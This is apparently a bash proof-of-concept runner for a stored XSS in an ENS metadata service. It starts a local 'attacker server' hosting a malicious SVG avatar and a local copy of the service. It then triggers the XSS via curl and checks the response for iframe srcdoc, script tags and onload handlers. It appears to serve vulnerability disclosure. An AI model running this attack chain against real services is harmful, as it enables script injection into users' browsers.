#!/bin/bash
# ============================================================
# PoC Runner Script for ENS Metadata XSS
# ============================================================
# This script demonstrates the full attack chain:
#   1. Starts attacker server (hosts malicious SVG)
#   2. Starts local ENS metadata service
#   3. Triggers XSS via curl
#   4. Shows the malicious HTML response
# ============================================================

set -e

echo "╔══════════════════════════════════════════════════════════════╗"
echo "║  ENS Metadata Service — Stored XSS via NFT SVG Avatar        ║"
echo "║  Target: template-document.ts (src/template-document.ts)    ║"
echo "║  Vector: SVG onload XSS via iframe srcdoc                   ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""

# Check dependencies
if ! command -v node &> /dev/null; then
    echo "❌ Node.js is required but not installed."
    exit 1
fi

# Install dependencies
echo "📦 Installing dependencies..."
cd "$(dirname "$0")"
npm install --silent 2>/dev/null
echo "✅ Dependencies installed"
echo ""

# Kill any existing servers on these ports
kill_port() {
    local port=$1
    local pid=$(lsof -ti:$port 2>/dev/null || true)
    if [ -n "$pid" ]; then
        echo "  Killing existing process on port $port (PID: $pid)"
        kill $pid 2>/dev/null || true
        sleep 1
    fi
}

kill_port 31337
kill_port 3000

echo ""
echo "🚀 STEP 1: Starting ATTACKER SERVER (port 31337)..."
node exploit-server/serve.mjs &
ATTACKER_PID=$!
sleep 2

echo ""
echo "🚀 STEP 2: Starting LOCAL ENS METADATA SERVICE (port 3000)..."
node local-ens-metadata/server.mjs &
SERVICE_PID=$!
sleep 2

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🔥 TRIGGERING XSS — requesting malicious avatar as HTML doc"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# Trigger XSS
curl -s -H "Sec-Fetch-Dest: document" -H "Accept: text/html" \
    "http://localhost:3000/mainnet/avatar/attacker.eth" \
    -o /tmp/xss-response.html

echo "✅ Response saved to /tmp/xss-response.html"
echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📊 ANALYSIS"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

echo "[1] HTTP Response headers:"
grep -E "HTTP|Content-Type" <(curl -sI -H "Sec-Fetch-Dest: document" \
    "http://localhost:3000/mainnet/avatar/attacker.eth") 2>/dev/null || true

echo ""
echo "[2] srcdoc iframe found:"
grep -o 'srcdoc="[^"]*"' /tmp/xss-response.html | head -1 | cut -c1-200

echo ""
echo "[3] Script tag in iframe content:"
grep -c "<script" /tmp/xss-response.html && echo "   ← ⚠️  <script> tag embedded!" || echo "   ✅ No raw script tags"

echo ""
echo "[4] SVG onload XSS:"
grep -o "onload=" /tmp/xss-response.html && echo "   ← ⚠️  onload= handler found!" || echo "   ✅ No onload handlers"

echo ""
echo "[5] Visual confirmation — open in browser:"
echo "   open http://localhost:3000/mainnet/avatar/attacker.eth"
echo ""
echo "   You should see:"
echo "   • Red overlay: '⚠️ XSS VULNERABILITY DETECTED'"
echo "   • Browser console: '🔥 XSS triggered!'"
echo ""

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🧹 Cleanup: killing servers (PIDs $ATTACKER_PID, $SERVICE_PID)"
kill $ATTACKER_PID $SERVICE_PID 2>/dev/null || true
echo "✅ Done"
